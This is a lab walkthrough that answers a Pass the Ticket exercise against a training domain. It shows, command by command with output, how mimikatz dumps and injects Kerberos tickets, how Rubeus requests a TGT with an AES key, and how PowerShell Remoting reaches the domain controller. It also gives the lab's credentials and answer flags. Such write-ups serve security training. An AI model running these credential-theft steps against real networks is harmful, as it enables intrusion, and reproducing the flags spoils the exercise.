### Pass the Ticket Exercise
 
IP: 10.129.239.30
 
---
 
### Question 1:
Connect to the target machine using RDP and the provided creds. Export all tickets present on the computer. How many users TGT did you collect?
 
I start off by RDP'ing into the environment with the credentials.
 
```diff
+ $ rdesktop -u Administrator -p AnotherC0mpl3xP4$$ 10.129.239.30
```
 
Inside the environment, I open cmd.exe and navigate to C:\tools to run mimikatz.exe and dump the tickets, then read the *.kirbi files to view how many TGT tickets I got.
 
```diff
+ c:\tools> mimikatz.exe
+ mimikatz # privilege::debug
+ mimikatz # sekurlsa::tickets /export
+ mimikatz # exit
+ C:\tools>dir *.kirbi
```
 
	 Volume in drive C has no label.
	 Volume Serial Number is B8B3-0D72
 
	 Directory of C:\tools
 
	12/02/2026  11:29 PM             1,705 [0;3e4]-0-0-40a50000-MS01$@cifs-DC01.inlanefreight.htb.kirbi
	12/02/2026  11:29 PM             1,703 [0;3e4]-0-1-40a50000-MS01$@DNS-dc01.inlanefreight.htb.kirbi
	12/02/2026  11:29 PM             1,739 [0;3e4]-0-2-40a50000-MS01$@GC-DC01.inlanefreight.htb.kirbi
	12/02/2026  11:29 PM             1,633 [0;3e4]-2-0-60a10000-MS01$@krbtgt-INLANEFREIGHT.HTB.kirbi
	12/02/2026  11:30 PM             1,633 [0;3e4]-2-1-40e00000-MS01$@krbtgt-INLANEFREIGHT.HTB.kirbi
	12/02/2026  11:30 PM             1,743 [0;3e7]-0-0-40a50000-MS01$@cifs-DC01.inlanefreight.htb.kirbi
	12/02/2026  11:30 PM             1,659 [0;3e7]-0-1-40a50000.kirbi
	12/02/2026  11:30 PM             1,705 [0;3e7]-0-2-40a50000-MS01$@LDAP-DC01.inlanefreight.htb.kirbi
	12/02/2026  11:30 PM             1,743 [0;3e7]-0-3-40a50000-MS01$@ldap-DC01.inlanefreight.htb.kirbi
	12/02/2026  11:30 PM             1,633 [0;3e7]-2-0-60a10000-MS01$@krbtgt-INLANEFREIGHT.HTB.kirbi
	12/02/2026  11:30 PM             1,633 [0;3e7]-2-1-40e00000-MS01$@krbtgt-INLANEFREIGHT.HTB.kirbi
	12/02/2026  11:29 PM             1,641 [0;5c253]-2-0-40e10000-julio@krbtgt-INLANEFREIGHT.HTB.kirbi
	12/02/2026  11:29 PM             1,623 [0;5cc16]-2-0-40e10000-john@krbtgt-INLANEFREIGHT.HTB.kirbi
	12/02/2026  11:30 PM             1,633 [0;5d552]-2-0-40e10000-david@krbtgt-INLANEFREIGHT.HTB.kirbi
	              14 File(s)         23,426 bytes
	               0 Dir(s)  17,981,370,368 bytes free
 
From this output, I can see I got the TGT ticket for 3 users.
 
&#x1F6A9; found **3**.
 
---
 
### Question 2:
Use john's TGT to perform a Pass the Ticket attack and retrieve the flag from the shared folder \\DC01.inlanefreight.htb\john
 
Next I perform a Pass the Ticket attack with mimikatz, importing the TGT ticket .kirbi file and then opening a PowerShell session with their ticket to view the file they have access to.
 
```diff
+ mimikatz # kerberos::ptt "C:\tools\[0;5cc16]-2-0-40e10000-john@krbtgt-INLANEFREIGHT.HTB.kirbi"
```
 
	* File: 'C:\tools\[0;5cc16]-2-0-40e10000-john@krbtgt-INLANEFREIGHT.HTB.kirbi': OK
 
```diff
+ mimikatz # exit
+ c:\tools> powershell
+ PS C:\tools> dir \\DC01.inlanefreight.htb\john
```
 
	    Directory: \\DC01.inlanefreight.htb\john
 
	Mode                LastWriteTime         Length Name
	----                -------------         ------ ----
	-a----         7/14/2022   3:54 PM             30 john.txt
 
```diff
+ PS C:\tools> type \\DC01.inlanefreight.htb\john\john.txt
```
 
	Learn1ng_M0r3_Tr1cks_with_J0hn
 
&#x1F6A9; found **Learn1ng_M0r3_Tr1cks_with_J0hn**.
 
---
 
### Question 3:
Use john's TGT to perform a Pass the Ticket attack and connect to the DC01 using PowerShell Remoting. Read the flag from C:\john\john.txt
 
Now I want to do PowerShell Remoting, but with the Rubeus createnetonly.
 
```diff
+ C:\tools>Rubeus.exe createnetonly /program:"C:\Windows\System32\cmd.exe" /show
```
 
In the new session.
 
```diff
+ C:\tools>Rubeus.exe asktgt /user:john /domain:inlanefreight.htb /aes256:9279bcbd40db957a0ed0d3856b2e67f9bb58e6dc7fc07207d0763ce2713f11dc /ptt
+ PS C:\tools> whoami
```
 
	ms01\administrator
 
```diff
+ PS C:\tools> Enter-PSSession -ComputerName DC01
+ [DC01]: PS C:\Users\john\Documents> whoami
```
 
	inlanefreight\john
 
```diff
+ [DC01]: PS C:\Users\john\Documents> cd C:\john
+ [DC01]: PS C:\John> type john.txt
```
 
	P4$$_th3_Tick3T_PSR
 
&#x1F6A9; found **P4$$_th3_Tick3T_PSR**.
